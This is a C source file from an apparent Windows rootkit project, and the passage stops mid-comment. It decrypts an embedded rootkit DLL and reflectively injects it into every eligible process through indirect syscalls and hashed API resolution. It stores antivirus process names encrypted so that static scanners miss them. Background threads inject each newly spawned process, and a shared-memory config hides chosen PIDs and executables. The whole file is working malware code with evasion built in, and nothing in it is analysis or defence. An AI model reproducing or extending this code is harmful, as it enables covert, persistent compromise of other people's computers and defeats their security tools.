#include "zerin.h"

#ifdef _WIN32

#include "rootkit.h"
#include "syscalls.h"
#include "indirect_syscalls.h"
#include "rk_dll_bytes.h"
#include "obf_strings_gen.h"

#include <psapi.h>
#include <stdio.h>
#include <string.h>

// Win32 API typedefs for runtime resolution (keep out of IAT)
typedef HANDLE (WINAPI *PFN_OpenProcess)(DWORD, BOOL, DWORD);
typedef LPVOID (WINAPI *PFN_VirtualAllocEx)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL   (WINAPI *PFN_WriteProcessMemory)(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);
typedef BOOL   (WINAPI *PFN_VirtualProtectEx)(HANDLE, LPVOID, SIZE_T, DWORD, PDWORD);
typedef BOOL   (WINAPI *PFN_VirtualFreeEx)(HANDLE, LPVOID, SIZE_T, DWORD);
typedef LPVOID (WINAPI *PFN_VirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL   (WINAPI *PFN_VirtualFree)(LPVOID, SIZE_T, DWORD);
typedef BOOL   (WINAPI *PFN_VirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);

// ============================================================================
// Reflective DLL injection engine + process monitor
//
// The rootkit DLL is embedded in encrypted form (ChaCha20). On first use,
// rk_decrypt_dll() decrypts it into a VirtualAlloc'd buffer. All injection
// operations use the decrypted buffer instead of the static array.
//
// Injects the embedded rootkit DLL into target processes using reflective
// injection: VirtualAllocEx + WriteProcessMemory + NtCreateThreadEx at the
// ReflectiveDllMain export offset. A background thread monitors for newly
// spawned processes and injects them automatically.
//
// Safety model (inspired by r77 rootkit):
//   1. Architecture check     — x64 DLL only into x64 processes
//   2. Protected process list — skip known-crashy processes
//   3. Critical process check — skip ProcessBreakOnTermination
//   4. Integrity level check  — skip Low IL / AppContainer / sandboxed
//   5. Already-injected check — DLL writes DOS header signature, returns
//                               FALSE if already present (injector cleans up)
// ============================================================================

// ---------------------------------------------------------------------------
// Decrypted DLL buffer (populated by rk_decrypt_dll)
// ---------------------------------------------------------------------------
static unsigned char *g_rk_dll_decrypted = NULL;
static unsigned int   g_rk_dll_size = 0;

int rk_decrypt_dll(void) {
    if (g_rk_dll_decrypted) return 0;  // Already decrypted
    if (RK_DLL_ENC_SIZE == 0) return -1;

    PFN_VirtualAlloc pVA = RESOLVE_API(HASH_KERNEL32, HASH_VirtualAlloc, PFN_VirtualAlloc);
    if (!pVA) return -2;
    g_rk_dll_decrypted = (unsigned char *)pVA(
        NULL, RK_DLL_ENC_SIZE,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!g_rk_dll_decrypted) return -2;

    // Decrypt using the embedded key/nonce
    chacha20_ctx_t ctx;
    chacha20_init(&ctx, RK_DLL_KEY, RK_DLL_NONCE, 0);
    chacha20_encrypt(&ctx, RK_DLL_ENC, g_rk_dll_decrypted, RK_DLL_ENC_SIZE);
    secure_zero(&ctx, sizeof(ctx));

    g_rk_dll_size = RK_DLL_ENC_SIZE;

#ifdef _DEBUG
    printf("[ROOTKIT] DLL decrypted: %u bytes\n", g_rk_dll_size);
#endif
    return 0;
}

// ---------------------------------------------------------------------------
// NT API typedefs (resolved at runtime via PEB walking)
// ---------------------------------------------------------------------------
typedef NTSTATUS (NTAPI *pNtCreateThreadEx)(
    PHANDLE         ThreadHandle,
    ACCESS_MASK     DesiredAccess,
    LPVOID          ObjectAttributes,
    HANDLE          ProcessHandle,
    LPVOID          StartRoutine,
    LPVOID          Argument,
    ULONG           CreateFlags,
    SIZE_T          ZeroBits,
    SIZE_T          StackSize,
    SIZE_T          MaximumStackSize,
    LPVOID          AttributeList
);

typedef NTSTATUS (NTAPI *pNtQueryInformationProcess)(
    HANDLE           ProcessHandle,
    ULONG            ProcessInformationClass,
    PVOID            ProcessInformation,
    ULONG            ProcessInformationLength,
    PULONG           ReturnLength
);

typedef NTSTATUS (NTAPI *pNtClose)(
    HANDLE Handle
);

// ProcessBreakOnTermination info class
#define ProcessBreakOnTermination 29

// Process access mask for injection
#define INJECT_ACCESS (PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | \
                       PROCESS_VM_WRITE | PROCESS_VM_READ | \
                       PROCESS_QUERY_INFORMATION)

// Max processes to enumerate
#define MAX_PIDS 4096

// How long to wait for the reflective loader thread (ms).
// r77 uses 100ms. Short timeout prevents blocking the injection loop.
#define INJECT_THREAD_TIMEOUT_MS 500

// Delay between successful injections (ms) to avoid overwhelming the system
#define INJECT_INTER_DELAY_MS 50

// Process monitor poll interval (ms) — demoted to 5s fallback since
// NtResumeThread hook is the primary new-process detection mechanism
#define MONITOR_POLL_INTERVAL_MS 5000

// ---------------------------------------------------------------------------
// Shared memory IPC constants (must match rootkit_dll/config.h)
// Names decrypted at runtime from obfuscated strings.
// ---------------------------------------------------------------------------
#define RK_SHM_RING_SIZE  256

typedef struct _RK_SHM {
    volatile LONG write_idx;
    volatile LONG read_idx;
    DWORD pids[RK_SHM_RING_SIZE];
    // Dynamic hiding config (written by agent, read by DLL hooks)
    volatile DWORD  hide_pid;
    wchar_t         hide_exe_name[260];
} RK_SHM, *PRK_SHM;

// Shared memory listener state
static volatile LONG g_shm_running = 0;
static HANDLE g_shm_thread = NULL;
static HANDLE g_shm_mapping = NULL;
static HANDLE g_shm_event = NULL;
static PRK_SHM g_shm_ptr = NULL;

// Process monitor state
static volatile LONG g_monitor_running = 0;
static HANDLE g_monitor_thread = NULL;

// Previous PID snapshot for monitor delta detection (protected by g_monitor_lock)
static DWORD g_prev_pids[MAX_PIDS];
static DWORD g_prev_pid_count = 0;
static CRITICAL_SECTION g_monitor_lock;
static volatile LONG g_monitor_lock_init = 0;

// ---------------------------------------------------------------------------
// Protected process names — never inject into these.
// Matches r77's exclusion list + additional crash-prone processes.
// ---------------------------------------------------------------------------
// Non-AV protected processes (safe to keep as plaintext — these are
// common Windows process names that don't trigger AV heuristics)
static const char *g_protected_base[] = {
    "csrss.exe", "smss.exe", "wininit.exe", "services.exe",
    "lsass.exe", "lsaiso.exe", "winlogon.exe", "fontdrvhost.exe", "dwm.exe",
    "MSBuild.exe",
    "RuntimeBroker.exe", "SearchHost.exe", "ShellExperienceHost.exe",
    "StartMenuExperienceHost.exe", "TextInputHost.exe", "SystemSettings.exe",
    "ApplicationFrameHost.exe", "LockApp.exe", "WidgetService.exe", "Widgets.exe",
    "conhost.exe", "OpenConsole.exe", "WindowsTerminal.exe",
    "WmiPrvSE.exe", "taskhostw.exe", "sihost.exe",
    "LogonUI.exe", "CredentialEnrollmentManager.exe",
    "ctfmon.exe", "dllhost.exe",
    NULL
};

// AV process names — decrypted at runtime to avoid static detection
#define AV_PROC_COUNT 5
static char g_av_procs[AV_PROC_COUNT][64];
static volatile LONG g_av_procs_init = 0;

static void init_av_proc_names(void) {
    if (InterlockedCompareExchange(&g_av_procs_init, 1, 0) != 0) return;
    obf_decrypt_to(OBF_MSMPENG, g_av_procs[0], sizeof(g_av_procs[0]));
    obf_decrypt_to(OBF_MPCMDRUN, g_av_procs[1], sizeof(g_av_procs[1]));
    obf_decrypt_to(OBF_MSSENSE, g_av_procs[2], sizeof(g_av_procs[2]));
    obf_decrypt_to(OBF_SECHEALTH, g_av_procs[3], sizeof(g_av_procs[3]));
    obf_decrypt_to(OBF_SGRMBROKER, g_av_procs[4], sizeof(g_av_procs[4]));
}

// ---------------------------------------------------------------------------
// is_same_architecture — check if target process matches our bitness
// Prevents injecting x64 DLL into x86 process or vice versa.
// ---------------------------------------------------------------------------
static bool is_same_architecture(HANDLE hProcess) {
    BOOL targetIsWow64 = FALSE;
    BOOL selfIsWow64 = FALSE;

    if (!IsWow64Process(hProcess, &targetIsWow64)) {
        return false;  // Can't determine — assume incompatible (safe default)
    }
    if (!IsWow64Process(GetCurrentProcess(), &selfIsWow64)) {
        return false;
    }

    return (targetIsWow64 == selfIsWow64);
}

// ---------------------------------------------------------------------------
// Case-insensitive string comparison helper
// ---------------------------------------------------------------------------
static int strcasecmp_local(const char *a, const char *b) {
    while (*a && *b) {
        char ca = *a, cb = *b;
        if (ca >= 'A' && ca <= 'Z') ca += 32;
        if (cb >= 'A' && cb <= 'Z') cb += 32;
        if (ca != cb) return (int)ca - (int)cb;
        a++;
        b++;
    }
    return (int)(unsigned char)*a - (int)(unsigned char)*b;
}

// ---------------------------------------------------------------------------
// is_protected_process — check if a process name is in the skip list
// ---------------------------------------------------------------------------
static bool is_protected_process(const char *name) {
    // Check non-AV list
    for (int i = 0; g_protected_base[i] != NULL; i++) {
        if (strcasecmp_local(name, g_protected_base[i]) == 0)
            return true;
    }
    // Check AV list (decrypted at runtime)
    init_av_proc_names();
    for (int i = 0; i < AV_PROC_COUNT; i++) {
        if (g_av_procs[i][0] && strcasecmp_local(name, g_av_procs[i]) == 0)
            return true;
    }
    return false;
}

// ---------------------------------------------------------------------------
// is_critical_process — check ProcessBreakOnTermination via NtQIP
// Processes with this flag set cause a BSOD if terminated.
// ---------------------------------------------------------------------------
static bool is_critical_process(HANDLE hProcess) {
    ULONG is_critical = 0;
    ULONG ret_len = 0;
    NTSTATUS status;

    if (indirect_syscalls_ready()) {
        status = sc_NtQueryInformationProcess(
            hProcess, ProcessBreakOnTermination,
            &is_critical, sizeof(is_critical), &ret_len);
    } else {
        pNtQueryInformationProcess NtQIP = RESOLVE_API(
            HASH_NTDLL, HASH_NtQueryInformationProcess, pNtQueryInformationProcess);
        if (!NtQIP) return true;
        status = NtQIP(hProcess, ProcessBreakOnTermination,
                        &is_critical, sizeof(is_critical), &ret_len);
    }

    if (status != 0) return true;  // Assume critical on failure
    return (is_critical != 0);
}

// ---------------------------------------------------------------------------
// get_process_integrity_level — returns the IL RID of a process.
// Returns 0 on failure (treated as "skip this process").
//
// Common values:
//   0x0000 = Untrusted
//   0x1000 = Low        (sandboxed browser tabs, AppContainers)
//   0x2000 = Medium     (normal user processes)
//   0x3000 = High       (elevated / admin)
//   0x4000 = System
//
// r77 only injects >= Medium (0x2000). We do the same.
// ---------------------------------------------------------------------------
#ifndef SECURITY_MANDATORY_MEDIUM_RID
#define SECURITY_MANDATORY_MEDIUM_RID 0x2000
#endif

static DWORD get_process_integrity_level(HANDLE hProcess) {
    HANDLE hToken = NULL;
    if (!OpenProcessToken(hProcess, TOKEN_QUERY, &hToken)) {
        return 0;
    }

    DWORD integrity = 0;
    DWORD needed = 0;

    // First call to get buffer size
    GetTokenInformation(hToken, TokenIntegrityLevel, NULL, 0, &needed);
    if (needed == 0) {
        CloseHandle(hToken);
        return 0;
    }

    TOKEN_MANDATORY_LABEL *pLabel = (TOKEN_MANDATORY_LABEL *)HeapAlloc(
        GetProcessHeap(), 0, needed);
    if (!pLabel) {
        CloseHandle(hToken);
        return 0;
    }

    if (GetTokenInformation(hToken, TokenIntegrityLevel, pLabel, needed, &needed)) {
        SID *pSid = (SID *)pLabel->Label.Sid;
        // The last sub-authority is the integrity level RID
        if (pSid->SubAuthorityCount > 0) {
            integrity = pSid->SubAuthority[pSid->SubAuthorityCount - 1];
        }
    }

    HeapFree(GetProcessHeap(), 0, pLabel);
    CloseHandle(hToken);
    return integrity;
}

// ---------------------------------------------------------------------------
// get_process_name — retrieve image filename for a process handle
// ---------------------------------------------------------------------------
static bool get_process_name(HANDLE hProcess, char *name_buf, size_t buf_size) {
    DWORD needed = 0;
    HMODULE hMod = NULL;

    if (!EnumProcessModules(hProcess, &hMod, sizeof(hMod), &needed)) {
        return false;
    }
    if (GetModuleBaseNameA(hProcess, hMod, name_buf, (DWORD)buf_size) == 0) {
        return false;
    }
    return true;
}

// ---------------------------------------------------------------------------
// find_reflective_export — parse PE export table of embedded DLL to find
// the RVA of "ReflectiveDllMain"
// ---------------------------------------------------------------------------
static DWORD find_reflective_export(const unsigned char *dll, unsigned int dll_size) {
    if (!dll || dll_size < sizeof(IMAGE_DOS_HEADER)) return 0;

    const IMAGE_DOS_HEADER *dos = (const IMAGE_DOS_HEADER *)dll;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return 0;

    if ((DWORD)dos->e_lfanew + sizeof(IMAGE_NT_HEADERS) > dll_size) return 0;

    const IMAGE_NT_HEADERS *nt = (const IMAGE_NT_HEADERS *)(dll + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return 0;

    DWORD export_rva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (export_rva == 0) return 0;

    const IMAGE_SECTION_HEADER *sections = (const IMAGE_SECTION_HEADER *)(
        (const uint8_t *)&nt->OptionalHeader + nt->FileHeader.SizeOfOptionalHeader);
    WORD num_sections = nt->FileHeader.NumberOfSections;

    #define RVA_TO_RAW(rva, sections, num_sections, raw_out) do { \
        raw_out = 0; \
        for (WORD _s = 0; _s < (num_sections); _s++) { \
            DWORD _va = (sections)[_s].VirtualAddress; \
            DWORD _sz = (sections)[_s].SizeOfRawData; \
            DWORD _vsize = (sections)[_s].Misc.VirtualSize; \
            if (_vsize == 0) _vsize = _sz; \
            if ((rva) >= _va && (rva) < _va + _vsize) { \
                raw_out = (sections)[_s].PointerToRawData + ((rva) - _va); \
                break; \
            } \
        } \
    } while(0)

    DWORD export_raw = 0;
    RVA_TO_RAW(export_rva, sections, num_sections, export_raw);
    if (export_raw == 0 || export_raw + sizeof(IMAGE_EXPORT_DIRECTORY) > dll_size) return 0;

    const IMAGE_EXPORT_DIRECTORY *exports = (const IMAGE_EXPORT_DIRECTORY *)(dll + export_raw);

    DWORD names_rva = exports->AddressOfNames;
    DWORD ordinals_rva = exports->AddressOfNameOrdinals;
    DWORD functions_rva = exports->AddressOfFunctions;

    DWORD names_raw = 0, ordinals_raw = 0, functions_raw = 0;
    RVA_TO_RAW(names_rva, sections, num_sections, names_raw);
    RVA_TO_RAW(ordinals_rva, sections, num_sections, ordinals_raw);
    RVA_TO_RAW(functions_rva, sections, num_sections, functions_raw);

    if (names_raw == 0 || ordinals_raw == 0 || functions_raw == 0) return 0;

    const DWORD *names = (const DWORD *)(dll + names_raw);
    const WORD *ordinals = (const WORD *)(dll + ordinals_raw);
    const DWORD *functions = (const DWORD *)(dll + functions_raw);

    for (DWORD i = 0; i < exports->NumberOfNames; i++) {
        DWORD name_rva = names[i];
        DWORD name_raw = 0;
        RVA_TO_RAW(name_rva, sections, num_sections, name_raw);
        if (name_raw == 0 || name_raw >= dll_size) continue;

        const char *func_name = (const char *)(dll + name_raw);

        size_t max_len = dll_size - name_raw;
        if (max_len < 18) continue;  /* strlen("ReflectiveDllMain") + 1 */

        /* Compare against decrypted export name */
        char rdm_name[32];
        obf_decrypt_to(OBF_REFLECTIVE_DLL_MAIN, rdm_name, sizeof(rdm_name));
        int match = (strcmp(func_name, rdm_name) == 0);
        obf_wipe(rdm_name, sizeof(rdm_name));
        if (match) {
            WORD ordinal = ordinals[i];
            if (ordinal >= exports->NumberOfFunctions) continue;
            DWORD func_rva = functions[ordinal];
            // Convert RVA to raw file offset — the DLL bytes in the
            // target process are in FILE layout, not memory-mapped layout.
            // Using the RVA directly would jump to the wrong code because
            // SectionAlignment (0x1000) != FileAlignment (0x200).
            DWORD func_raw = 0;
            RVA_TO_RAW(func_rva, sections, num_sections, func_raw);
            return func_raw;
        }
    }

    #undef RVA_TO_RAW

    return 0;
}

// ===========================================================================
// rootkit_inject_pid — inject the rootkit DLL into a single process
//
// Returns:
//    0  = success
//   -1  = no DLL embedded
//   -2  = skipped (self, idle, system)
//   -3  = reflective export not found
//   -4  = OpenProcess failed
//   -5  = critical process (ProcessBreakOnTermination)
//   -6  = protected process name
//   -7  = VirtualAllocEx failed
//   -8  = WriteProcessMemory failed
//   -9  = NtCreateThreadEx not resolved
//  -10  = NtCreateThreadEx failed
//  -11  = thread wait failed
//  -12  = architecture mismatch
//  -13  = can't get process name
//  -14  = already injected (DllMain returned FALSE)
//  -15  = low integrity / sandboxed
//  -16  = VirtualProtectEx failed (RW→RX)
// ===========================================================================
int rootkit_inject_pid(uint32_t pid) {
    // Guard: no DLL available (not decrypted or placeholder)
    if (!g_rk_dll_decrypted || g_rk_dll_size == 0) return -1;

    // Skip Idle (0), System (4), and our own PID
    DWORD my_pid = GetCurrentProcessId();
    if (pid == 0 || pid == 4 || pid == my_pid) return -2;

    // Find ReflectiveDllMain export offset in the decrypted DLL
    DWORD reflective_rva = find_reflective_export(g_rk_dll_decrypted, g_rk_dll_size);
    if (reflective_rva == 0) return -3;

    // Open target process
    PFN_OpenProcess pOP = RESOLVE_API(HASH_KERNEL32, HASH_OpenProcess, PFN_OpenProcess);
    if (!pOP) return -4;
    HANDLE hProcess = pOP(INJECT_ACCESS, FALSE, pid);
    if (!hProcess) return -4;

    // --- Safety gauntlet (all checks must pass) ---

    // 1. Architecture match (don't inject x64 DLL into x86 process)
    if (!is_same_architecture(hProcess)) {
        CloseHandle(hProcess);
        return -12;
    }

    // 2. Critical process check (ProcessBreakOnTermination → BSOD if killed)
    if (is_critical_process(hProcess)) {
        CloseHandle(hProcess);
        return -5;
    }

    // 3. Process name against exclusion list
    char proc_name[260] = {0};
    if (get_process_name(hProcess, proc_name, sizeof(proc_name))) {
        if (is_protected_process(proc_name)) {
            CloseHandle(hProcess);
            return -6;
        }
    } else {
        // Can't get process name → likely a system/protected process
        CloseHandle(hProcess);
        return -13;
    }

    // 4. Integrity level check — skip Low IL, Untrusted, AppContainer.
    //    These are sandboxed processes that crash when injected (browser
    //    renderer tabs, UWP apps, etc.). r77 does the same check.
    DWORD il = get_process_integrity_level(hProcess);
    if (il < SECURITY_MANDATORY_MEDIUM_RID) {
        CloseHandle(hProcess);
        return -15;
    }

    // --- All checks passed — proceed with injection ---

    // Allocate memory in target process as RW (not RWX) to avoid
    // triggering AV heuristics on PAGE_EXECUTE_READWRITE allocations.
    // After writing, we change protection to RX.
    LPVOID remote_base = NULL;
    if (indirect_syscalls_ready()) {
        PVOID base_addr = NULL;
        SIZE_T region_size = g_rk_dll_size;
        NTSTATUS alloc_st = sc_NtAllocateVirtualMemory(
            hProcess, &base_addr, 0, &region_size,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        remote_base = (alloc_st == 0) ? base_addr : NULL;
    } else {
        PFN_VirtualAllocEx pVAX = RESOLVE_API(HASH_KERNEL32, HASH_VirtualAllocEx, PFN_VirtualAllocEx);
        if (pVAX)
            remote_base = pVAX(hProcess, NULL, g_rk_dll_size,
                MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    }
    if (!remote_base) {
        CloseHandle(hProcess);
        return -7;
    }

    // Write decrypted DLL bytes into target process
    SIZE_T written = 0;
    if (indirect_syscalls_ready()) {
        NTSTATUS write_st = sc_NtWriteVirtualMemory(
            hProcess, remote_base, (PVOID)g_rk_dll_decrypted,
            g_rk_dll_size, &written);
        if (write_st != 0 || written != g_rk_dll_size) {
            PVOID free_base = remote_base;
            SIZE_T free_size = 0;
            sc_NtFreeVirtualMemory(hProcess, &free_base, &free_size, MEM_RELEASE);
            CloseHandle(hProcess);
            return -8;
        }
    } else {
        PFN_WriteProcessMemory pWPM = RESOLVE_API(HASH_KERNEL32, HASH_WriteProcessMemory, PFN_WriteProcessMemory);
        PFN_VirtualFreeEx pVFX = RESOLVE_API(HASH_KERNEL32, HASH_VirtualFreeEx, PFN_VirtualFreeEx);
        if (!pWPM || !pWPM(hProcess, remote_base, g_rk_dll_decrypted, g_rk_dll_size, &written) ||
            written != g_rk_dll_size) {
            if (pVFX) pVFX(hProcess, remote_base, 0, MEM_RELEASE);
            CloseHandle(hProcess);
            return -8;
        }
    }

    // Change memory protection from RW to RX now that write is complete
    {
        DWORD old_protect = 0;
        BOOL prot_ok = FALSE;
        if (indirect_syscalls_ready()) {
            PVOID prot_base = remote_base;
            SIZE_T prot_size = g_rk_dll_size;
            ULONG prot_old = 0;
            NTSTATUS prot_st = sc_NtProtectVirtualMemory(
                hProcess, &prot_base, &prot_size, PAGE_EXECUTE_READ, &prot_old);
            prot_ok = (prot_st == 0);
        } else {
            PFN_VirtualProtectEx pVPX = RESOLVE_API(HASH_KERNEL32, HASH_VirtualProtectEx, PFN_VirtualProtectEx);
            if (pVPX)
                prot_ok = pVPX(hProcess, remote_base, g_rk_dll_size,
                               PAGE_EXECUTE_READ, &old_protect);
        }
        if (!prot_ok) {
            if (indirect_syscalls_ready()) {
                PVOID free_base = remote_base;
                SIZE_T free_size = 0;
                sc_NtFreeVirtualMemory(hProcess, &free_base, &free_size, MEM_RELEASE);
            } else {
                PFN_VirtualFreeEx pVFX = RESOLVE_API(HASH_KERNEL32, HASH_VirtualFreeEx, PFN_VirtualFreeEx);
                if (pVFX) pVFX(hProcess, remote_base, 0, MEM_RELEASE);
            }
            CloseHandle(hProcess);
            return -16;
        }
    }

    // Calculate remote entry point: base + ReflectiveDllMain RVA
    LPVOID remote_entry = (LPVOID)((ULONG_PTR)remote_base + reflective_rva);

    // Create remote thread via NtCreateThreadEx (works cross-session,
    // unlike CreateRemoteThread on older Windows)
    HANDLE hThread = NULL;
    NTSTATUS status;

    if (indirect_syscalls_ready()) {
        status = sc_NtCreateThreadEx(
            &hThread, THREAD_ALL_ACCESS, NULL,
            hProcess, remote_entry, remote_base,
            0, 0, 0, 0, NULL);
    } else {
        pNtCreateThreadEx NtCreateThread = RESOLVE_API(
            HASH_NTDLL, HASH_NtCreateThreadEx, pNtCreateThreadEx);
        if (!NtCreateThread) {
            PFN_VirtualFreeEx pVFX2 = RESOLVE_API(HASH_KERNEL32, HASH_VirtualFreeEx, PFN_VirtualFreeEx);
            if (pVFX2) pVFX2(hProcess, remote_base, 0, MEM_RELEASE);
            CloseHandle(hProcess);
            return -9;
        }
        status = NtCreateThread(
            &hThread, THREAD_ALL_ACCESS, NULL,
            hProcess, remote_entry, remote_base,
            0, 0, 0, 0, NULL);
    }

    if (status != 0 || !hThread) {
        if (indirect_syscalls_ready()) {
            PVOID free_base = remote_base;
            SIZE_T free_size = 0;
            sc_NtFreeVirtualMemory(hProcess, &free_base, &free_size, MEM_RELEASE);
        } else {
            PFN_VirtualFreeEx pVFX3 = RESOLVE_API(HASH_KERNEL32, HASH_VirtualFreeEx, PFN_VirtualFreeEx);
            if (pVFX3) pVFX3(hProcess, remote_base, 0, MEM_RELEASE);
        }
        CloseHandle(hProcess);
        return -10;
    }

    // Wait for the reflective loader to finish. Short timeout so we don't
    // stall the injection loop if a thread hangs.
    DWORD wait_result = WaitForSingleObject(hThread, INJECT_THREAD_TIMEOUT_MS);

    int ret = -11;

    if (wait_result == WAIT_OBJECT_0) {
        // Thread finished — check exit code.
        // DllMain returns TRUE (1) on success, FALSE (0) if already injected.
        DWORD exit_code = 0;
        GetExitCodeThread(hThread, &exit_code);

        if (exit_code != 0) {
            // Success — DLL loaded and hooks installed
            InterlockedIncrement((volatile LONG *)&g_rootkit_injected_count);
            ret = 0;
        } else {
            // DllMain returned FALSE — already injected or init failed.
            // Clean up the remote allocation since the DLL didn't keep it.
            if (indirect_syscalls_ready()) {
                PVOID free_base = remote_base;
                SIZE_T free_size = 0;
                sc_NtFreeVirtualMemory(hProcess, &free_base, &free_size, MEM_RELEASE);
            } else {
                PFN_VirtualFreeEx pVFX4 = RESOLVE_API(HASH_KERNEL32, HASH_VirtualFreeEx, PFN_VirtualFreeEx);
                if (pVFX4) pVFX4(hProcess, remote_base, 0, MEM_RELEASE);
            }
            ret = -14;
        }
    } else if (wait_result == WAIT_TIMEOUT) {
        // Thread still running — the reflective loader is taking long.
        // Don't free remote_base since the thread is still using it.
        // Count as success since it's likely still loading.
        InterlockedIncrement((volatile LONG *)&g_rootkit_injected_count);
        ret = 0;
    }
    // else: WAIT_FAILED — something went wrong, ret stays -11

    // Close thread handle
    if (indirect_syscalls_ready()) {
        sc_NtClose(hThread);
    } else {
        pNtClose NtClose = RESOLVE_API(HASH_NTDLL, HASH_NtClose, pNtClose);
        if (NtClose) {
            NtClose(hThread);
        } else {
            CloseHandle(hThread);
        }
    }

    CloseHandle(hProcess);
    return ret;
}

// ===========================================================================
// rootkit_inject_all — inject into all running processes
// ===========================================================================
int rootkit_inject_all(void) {
    if (!g_rk_dll_decrypted || g_rk_dll_size == 0) return -1;

    DWORD pids[MAX_PIDS];
    DWORD bytes_returned = 0;

    if (!EnumProcesses(pids, sizeof(pids), &bytes_returned)) {
        return -2;
    }

    DWORD num_pids = bytes_returned / sizeof(DWORD);
    int success_count = 0;

    for (DWORD i = 0; i < num_pids; i++) {
        int result = rootkit_inject_pid(pids[i]);
        if (result == 0) {
            success_count++;
            // Delay between successful injections to avoid overwhelming
            // the system with concurrent DLL loads
            Sleep(INJECT_INTER_DELAY_MS);
        }
        // Failures are expected and silently skipped — many processes
        // won't be injectable due to permissions, architecture, etc.
    }

    return success_count;
}

// ===========================================================================
// Process monitor — background thread that injects newly spawned processes
// ===========================================================================

static DWORD WINAPI monitor_thread_proc(LPVOID param) {
    (void)param;

    // Take initial snapshot
    DWORD current_pids[MAX_PIDS];
    DWORD bytes_returned = 0;

    EnterCriticalSection(&g_monitor_lock);
    if (EnumProcesses(g_prev_pids, sizeof(g_prev_pids), &bytes_returned)) {
        g_prev_pid_count = bytes_returned / sizeof(DWORD);
    }
    LeaveCriticalSection(&g_monitor_lock);

    while (InterlockedCompareExchange(&g_monitor_running, 1, 1) == 1) {
        Sleep(MONITOR_POLL_INTERVAL_MS);

        bytes_returned = 0;
        if (!EnumProcesses(current_pids, sizeof(current_pids), &bytes_returned)) {
            continue;
        }
        DWORD current_count = bytes_returned / sizeof(DWORD);

        EnterCriticalSection(&g_monitor_lock);

        // Find newly spawned PIDs (in current but not in previous snapshot)
        for (DWORD i = 0; i < current_count; i++) {
            DWORD pid = current_pids[i];
            bool found = false;

            for (DWORD j = 0; j < g_prev_pid_count; j++) {
                if (g_prev_pids[j] == pid) {
                    found = true;
                    break;
                }
            }

            if (!found) {
                // New process detected — release lock during injection
                // to avoid holding it during slow operations
                LeaveCriticalSection(&g_monitor_lock);

                // Brief delay to let the process finish initializing.
                // Injecting too early (before ntdll is fully mapped) can crash.
                Sleep(50);

                rootkit_inject_pid(pid);
                EnterCriticalSection(&g_monitor_lock);
            }
        }

        // Update snapshot
        memcpy(g_prev_pids, current_pids, current_count * sizeof(DWORD));
        g_prev_pid_count = current_count;

        LeaveCriticalSection(&g_monitor_lock);
    }

    return 0;
}

// ===========================================================================
// rootkit_start_monitor — launch the background process monitor thread
// ===========================================================================
int rootkit_start_monitor(void) {
    if (!g_rk_dll_decrypted || g_rk_dll_size == 0) return -1;

    // Don't start if already running
    if (InterlockedCompareExchange(&g_monitor_running, 1, 0) != 0) {
        return 0;  // Already running
    }

    // Initialize lock once (thread-safe via InterlockedCompareExchange)
    if (InterlockedCompareExchange(&g_monitor_lock_init, 1, 0) == 0) {
        InitializeCriticalSection(&g_monitor_lock);
    }

    g_monitor_thread = CreateThread(
        NULL, 0,
        monitor_thread_proc,
        NULL, 0, NULL
    );

    if (!g_monitor_thread) {
        InterlockedExchange(&g_monitor_running, 0);
        return -2;
    }

    return 0;
}

// ===========================================================================
// rootkit_stop_monitor — signal the monitor thread to stop and wait
// ===========================================================================
void rootkit_stop_monitor(void) {
    if (InterlockedCompareExchange(&g_monitor_running, 0, 1) != 1) {
        return;  // Not running
    }

    if (g_monitor_thread) {
        WaitForSingleObject(g_monitor_thread, 3000);
        CloseHandle(g_monitor_thread);
        g_monitor_thread = NULL;
    }

    if (g_monitor_lock_init) {
        EnterCriticalSection(&g_monitor_lock);
        g_prev_pid_count = 0;
        LeaveCriticalSection(&g_monitor_lock);
        DeleteCriticalSection(&g_monitor_lock);
        InterlockedExchange(&g_monitor_lock_init, 0);
    }
}

// ===========================================================================
// Shared memory listener — receives child PIDs from NtResumeThread hook
//
// The rootkit DLL's NtResumeThread hook writes new child PIDs into a
// shared memory ring buffer and signals an event. This thread waits on
// the event and injects each reported PID using the existing injection
// engine. This is the PRIMARY new-process detection mechanism.
// ===========================================================================

static DWORD WINAPI shm_listener_thread_proc(LPVOID param) {
    (void)param;

    while (InterlockedCompareExchange(&g_shm_running, 1, 1) == 1) {
        // Wait for signal from hooked processes (1s timeout for shutdown check)
        WaitForSingleObject(g_shm_event, 1000);

        if (!g_shm_ptr) continue;

        // Drain all pending PIDs from the ring buffer
        LONG write = g_shm_ptr->write_idx;
        LONG read = g_shm_ptr->read_idx;

        while (read < write) {
            DWORD pid = g_shm_ptr->pids[(unsigned)read % RK_SHM_RING_SIZE];
            InterlockedIncrement(&g_shm_ptr->read_idx);
            read++;

            if (pid == 0 || pid == 4) continue;

            // Brief delay to let the child process finish ntdll initialization.
            // NtResumeThread fires very early — the child needs a moment.
            Sleep(15);

            rootkit_inject_pid(pid);
        }
    }

    return 0;
}

// ===========================================================================
// rootkit_start_shm_listener — create shared memory + event and start listener
// ===========================================================================
int rootkit_start_shm_listener(void) {
    if (!g_rk_dll_decrypted || g_rk_dll_size == 0) return -1;

    // Don't start if already running
    if (InterlockedCompareExchange(&g_shm_running, 1, 0) != 0) {
        return 0;
    }

    // Decrypt SHM/EVT names to narrow, then widen
    char shm_narrow[64], evt_narrow[64];
    wchar_t shm_wide[64], evt_wide[64];
    obf_decrypt_to(OBF_SHM_NAME, shm_narrow, sizeof(shm_narrow));
    obf_decrypt_to(OBF_EVT_NAME, evt_narrow, sizeof(evt_narrow));
    MultiByteToWideChar(CP_ACP, 0, shm_narrow, -1, shm_wide, 64);
    MultiByteToWideChar(CP_ACP, 0, evt_narrow, -1, evt_wide, 64);
    obf_wipe(shm_narrow, sizeof(shm_narrow));
    obf_wipe(evt_narrow, sizeof(evt_narrow));

    // Create shared memory section.
    // NOTE: NULL DACL is intentional here. The shared memory region must be
